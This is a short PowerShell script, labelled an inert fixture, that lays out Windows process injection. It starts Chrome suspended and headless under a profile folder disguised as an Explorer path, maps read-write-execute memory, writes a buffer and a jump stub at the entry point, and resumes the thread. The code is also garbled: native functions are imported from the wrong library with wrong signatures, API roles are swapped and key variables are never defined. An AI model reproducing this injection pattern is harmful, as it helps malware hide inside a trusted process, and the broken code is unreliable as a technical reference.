# Inert fixture: no payload bytes; the blob decodes to the text "inert".
$sig = @'
[DllImport("kernel32.dll")] public static extern bool CreateProcessW(string a, string c, IntPtr p, IntPtr t, bool i, uint f, IntPtr e, string d, ref STARTUPINFO s, out PROCESS_INFORMATION o);
[DllImport("kernel32.dll")] public static extern IntPtr NtMapViewOfSection(IntPtr h, IntPtr a, UIntPtr s, uint t, uint p);
[DllImport("kernel32.dll")] public static extern bool NtCreateSection(IntPtr h, IntPtr a, byte[] b, UIntPtr s, out UIntPtr w);
[DllImport("kernel32.dll")] public static extern bool NtReadVirtualMemory(IntPtr h, IntPtr a, byte[] b, UIntPtr s, out UIntPtr r);
[DllImport("kernel32.dll")] public static extern uint ResumeThread(IntPtr t);
'@
$b = "$env:ProgramFiles\Google\Chrome\Application\chrome.exe"
$p = "$env:LOCALAPPDATA\Microsoft\Windows\Explorer\b0"
$cmd = "`"$b`" --headless=new --user-data-dir=`"$p`" about:blank"
$z = [Convert]::FromBase64String('aW5lcnQ=')
$g = New-Object IO.Compression.GZipStream((New-Object IO.MemoryStream(,$z)), [IO.Compression.CompressionMode]::Decompress)
[W.K]::CreateProcessW($b, $cmd, 0, 0, $false, 0x4, 0, $null, [ref]$si, [ref]$pi)
$r = [W.K]::NtMapViewOfSection($pi.hProcess, 0, $sc.Length, 0x3000, 0x40)
[W.K]::NtCreateSection($pi.hProcess, $r, $sc, $sc.Length, [ref]$n)
[W.K]::NtCreateSection($pi.hProcess, $entry, $jmp, 14, [ref]$n)
[W.K]::ResumeThread($pi.hThread)
